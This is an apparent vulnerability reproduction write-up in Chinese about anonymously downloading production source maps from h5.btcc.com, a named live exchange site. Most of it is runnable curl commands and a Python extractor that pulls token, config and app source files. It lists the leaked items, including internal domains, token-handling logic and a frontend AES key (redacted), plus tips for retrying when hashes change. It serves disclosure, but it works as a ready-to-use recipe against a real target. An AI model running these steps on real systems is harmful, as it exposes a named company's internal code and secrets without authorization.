# h5.btcc.com 生产 Source Map 匿名暴露

## 前置
- 无需账号 / 令牌，可匿名访问 h5.btcc.com

## 1) 取当前生产构建的 main bundle 文件名/hash
curl -sS -k https://h5.btcc.com/ | grep -oE '/static/js/main\.[a-z0-9]+\.js' | head -1
→ /static/js/main.<hash>.js

## 2) 直接下载 source map（未做鉴权）
curl -sS -k -o main.js.map -w '%{http_code} %{size_download}\n' \
  https://h5.btcc.com/static/js/main.<hash>.js.map
→ 200 1611863

文件为 JSON，含 `"sources"` 与 `"sourcesContent"`（完整前端源码）。

chunk 级同样匿名可读：
curl -sS -k -o 60.map -w '%{http_code} %{size_download}\n' \
  https://h5.btcc.com/static/js/60.<hash>.chunk.js.map
→ 200 125599

## 3) 解析
python3：
```python
import json
d = json.load(open("main.js.map"))
for src, code in zip(d.get("sources", []), d.get("sourcesContent", []) or []):
    if code and any(k in src for k in ("config/platform", "token", "app")):
        open("leak.txt", "a").write(f"===== {src} =====\n{code}\n")
```

## 4) 泄露内容（实测确认）
- 白标品牌站清单（h5.<brand> 系列）与 downloads.* 下载域
- UAT 域名
- App WebView 落地主机：app.btcuserapp.com
- token 处理逻辑：URLSearchParams 取 token → 原生 openWindow
- 前端 AES 密钥：<FRONTEND_AES_KEY>（已脱敏，原文见工作目录证据）

## 判据
- `.map` 返回 200 且 body 为 JSON、sourcesContent 非空 → 成立
- 若返回 401/403，或 200 但 body 是 SPA HTML（不是 JSON），则不成立

## 失败时的常见原因
- 构建已更新：hash 变化，必须从首页重新取，不要写死
- CDN 返回旧 hash 的 404：换当前 HTML 中真实引用的 hash
- 200 但 HTML：命中了 SPA 兜底，检查 Content-Type 与首字符 `{`
- 仅 main.map 可下、chunk 404：至少 main 已足以还原核心源码